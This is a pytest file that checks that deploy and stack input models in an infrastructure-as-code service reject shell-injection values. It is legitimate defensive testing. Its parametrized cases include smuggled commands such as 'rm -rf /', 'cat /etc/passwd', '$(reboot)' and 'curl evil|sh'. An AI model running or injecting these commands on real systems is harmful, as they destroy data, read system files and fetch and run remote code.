# SPDX-License-Identifier: Apache-2.0
# Copyright (c) 2021-2026 Diego Hernan La Falce (D10S0VSkY-OSS)

"""Input DTO validation: identifiers/paths reject shell-injection characters.

These constraints are the API-boundary defense for the worker's IaC execution.
"""

import pytest
from pydantic import ValidationError

from src.deploy.domain.entities.deploy import DeployCreate
from src.stacks.domain.stacks import StackCreate

VALID_DEPLOY = {
    "name": "web-01",
    "squad": "team_a",
    "stack_name": "aws_vpc",
    "environment": "dev",
    "variables": {"region": "eu-west-1"},
}


def test_deploy_create_accepts_valid():
    d = DeployCreate(**VALID_DEPLOY, tfvar_file="terraform.tfvars", project_path="modules/net")
    assert d.name == "web-01"
    assert d.tfvar_file == "terraform.tfvars"


@pytest.mark.parametrize(
    ("field", "value"),
    [
        ("name", "web; rm -rf /"),
        ("name", "$(id)"),
        ("squad", "team a"),
        ("environment", "dev|cat /etc/passwd"),
        ("tfvar_file", "x.tfvars; curl evil|sh"),
        ("project_path", "../$(whoami)"),
    ],
)
def test_deploy_create_rejects_injection(field, value):
    payload = {**VALID_DEPLOY, field: value}
    with pytest.raises(ValidationError):
        DeployCreate(**payload)


def test_deploy_create_accepts_tags():
    d = DeployCreate(**VALID_DEPLOY, tags=["prod", "db_1", "team-a"])
    assert d.tags == ["prod", "db_1", "team-a"]


def test_deploy_create_tags_default_none():
    assert DeployCreate(**VALID_DEPLOY).tags is None


@pytest.mark.parametrize("bad_tag", ["bad/tag", "with$char", "x" * 51, ""])
def test_deploy_create_rejects_invalid_tags(bad_tag):
    with pytest.raises(ValidationError):
        DeployCreate(**VALID_DEPLOY, tags=[bad_tag])


def test_stack_create_accepts_valid_git_url():
    s = StackCreate(
        stack_name="aws_vpc",
        git_repo="https://gitlab.com/org/aws_vpc_tf.git",
        description="a reasonably long stack description here",
    )
    assert s.git_repo.endswith(".git")


@pytest.mark.parametrize(
    "git_repo",
    [
        "https://x.git; rm -rf /",
        "https://x.git && curl evil|sh",
        "$(reboot)",
    ],
)
def test_stack_create_rejects_git_injection(git_repo):
    with pytest.raises(ValidationError):
        StackCreate(
            stack_name="aws_vpc",
            git_repo=git_repo,
            description="a reasonably long stack description here",
        )
